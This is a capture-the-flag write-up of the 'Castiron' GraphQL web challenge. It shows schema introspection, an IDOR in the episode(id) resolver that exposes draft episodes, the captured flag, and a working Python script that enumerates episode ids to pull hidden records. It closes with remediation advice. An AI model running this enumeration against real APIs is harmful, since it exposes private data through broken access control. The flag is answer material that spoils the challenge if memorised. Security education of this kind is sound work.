---
title: "Hack The Holidays CTF 2026: Castiron (Web, GraphQL IDOR)"
description: "An unpublished podcast episode, reachable by its id."
date: 2026-12-28 21:10:00 +0000
categories: [Writeups, Hack The Holidays CTF 2026]
hidden: true
tags: [ctf, hacktheholidays, web, graphql, idor, broken-access-control]
---

## Challenge Summary

| Attribute | Details |
|:---|:---|
| **Event** | [Hack The Holidays CTF 2026](https://peshawarpentesters.org/) |
| **Category** | Web / IDOR (BOLA) via GraphQL |
| **Difficulty** | Medium (150 pts) |
| **Platform** | WebVerse Labs |
| **Flag** | `WEBVERSE{ece3af0b3da47228eccd979b0007b912}` |
| **Solved By** | **0xR3v3ng3r** |

---

### IDOR on a GraphQL resolver that ignores publication status

**Overview.** Castiron is a podcast hosting platform. You browse the directory, open a show, and listen to public episodes. When an app has a "published / unpublished" notion and an API that fetches an item by identifier, IDOR (Insecure Direct Object Reference) comes to mind immediately: ask for an identifier you are not supposed to see.

**Reconnaissance: a GraphQL API.** Inspecting the front-end JavaScript (`/public/js/studio.js`), the app relies on a GraphQL API exposed at `/graphql`. GraphQL is interesting for an attacker because it is often self-documenting: you can query its schema (introspection) to learn every available query. Introspection reveals, among others:

```graphql
type Query {
  shows: [Show]
  show(slug: String!): Show
  episodes(showSlug: String!): [Episode]
  featured(limit: Int): [Episode]
  episode(id: ID!): Episode      # fetch ONE episode BY ID
  studio: Studio
}
```

![GraphQL schema introspection](/assets/img/posts/hack-the-holidays-2026/castiron/fig1_schema.png){: .shadow .rounded-10 }

The `episode(id)` query jumps out: it returns one episode from its numeric identifier, independent of the show. A perfect IDOR candidate.

**The vulnerability: `episode(id)` does not check publication.** The public lists (`episodes(showSlug)`, `featured`) only return published episodes. But `episode(id)` fetches the object directly by its primary key, without checking its status (`published` / `draft`) or the requester's rights. By simply enumerating ids `1, 2, 3, ...`, we also reach draft episodes, invisible in the public UI. We ask each id for its status and show notes:

```graphql
query($id: ID!){ episode(id:$id){ id title status showNotes } }
```

**Flag capture.** Walking the ids, episode id = 7 ("The Last Pour") comes back with `status: "draft"`. Its show notes contain a preview access key:

![Draft episode id=7 and its flag](/assets/img/posts/hack-the-holidays-2026/castiron/fig2_flag.png){: .shadow .rounded-10 }

```
episode 7 : status='draft'  title='The Last Pour'
showNotes: "...Preview access key: WEBVERSE{ece3af0b3da47228eccd979b0007b912}"
```

**Flag:** `WEBVERSE{ece3af0b3da47228eccd979b0007b912}`

### Final exploit (A to Z)

`exploit.py` queries `/graphql` in a loop on `episode(id)` for `id = 1..40`, prints each episode's status and extracts the flag from the draft's show notes.

```bash
python exploit.py https://<instance>.mystery-challenges.webverselabs-pro.com
```

{% raw %}
```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Exploit A-Z - Challenge "Castiron" (Hack The Holiday's 2026, MEDIUM, 150 pts)
-----------------------------------------------------------------------------
Hebergeur de podcasts. Le front interroge une API GraphQL (/graphql). La query
`episode(id)` renvoie un episode PAR SON ID, sans verifier son statut de
publication : c'est une IDOR qui expose les episodes en brouillon (draft).
En enumerant les ids, on trouve un episode non publie dont les showNotes
contiennent une "Preview access key" = le flag.

Usage : python exploit.py https://<instance>...
"""
import sys, re, requests

BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://localhost"

def gql(query, variables=None):
    r = requests.post(BASE + "/graphql",
                      json={"query": query, "variables": variables or {}}, timeout=20)
    return r.json()

Q = """query($id: ID!){ episode(id:$id){ id title status showNotes } }"""

def main():
    for i in range(1, 41):
        try:
            data = gql(Q, {"id": str(i)}).get("data", {}).get("episode")
        except Exception:
            continue
        if not data:
            continue
        print(f"[*] episode {i}: status={data.get('status')!r} title={data.get('title')!r}")
        blob = (data.get("showNotes") or "")
        m = re.search(r"WEBVERSE\{[^}]+\}", blob)
        if m:
            print("\n[+] FLAG (episode draft id=%s) :" % i, m.group(0))
            return
    print("[-] flag non trouve dans episodes 1..40")

if __name__ == "__main__":
    main()
```
{% endraw %}

### Analysis

**The attack path, end to end.** The front end reveals a GraphQL API at `/graphql`. Its introspection exposes an `episode(id)` query that returns an episode by identifier. Unlike the public lists, this query does not filter on publication status: enumerating identifiers reaches draft episodes. Episode `id=7` (unpublished) contains a "Preview access key" in its notes, which is the flag.

**The logic behind the challenge.** This is an Insecure Direct Object Reference (IDOR, CWE-639) combined with a missing object-level access control, precisely the API1 (BOLA) category of the OWASP API Security Top 10. The classic GraphQL trap is to believe that, because data is not listed in the UI, it is protected: in reality each resolver must enforce its own checks. Here the `episode(id)` resolver returns the raw object from the database without checking the `draft/published` status or that the requester is allowed to see it. GraphQL introspection, often left enabled, makes discovering this surface even easier. The secret (preview key) was moreover placed in a business data field (`showNotes`) reachable via the API, which worsens the leak.

**How to fix it.** Each resolver must enforce object-level authorization: `episode(id)` should return an episode only if it is published, or if the authenticated user is allowed to see it (a draft of their own show, an editor role). Always filter on `status` for anonymous access, and never rely on the mere fact that an id is "not listed". In addition: disable introspection in production to shrink the recon surface, use non-guessable identifiers (UUID) to make enumeration harder, and above all do not store secrets (access keys) in content fields exposed by the API; a preview secret should be an ephemeral token verified server-side, never a readable string in the episode notes.

---

*Challenge solved by **0xR3v3ng3r***
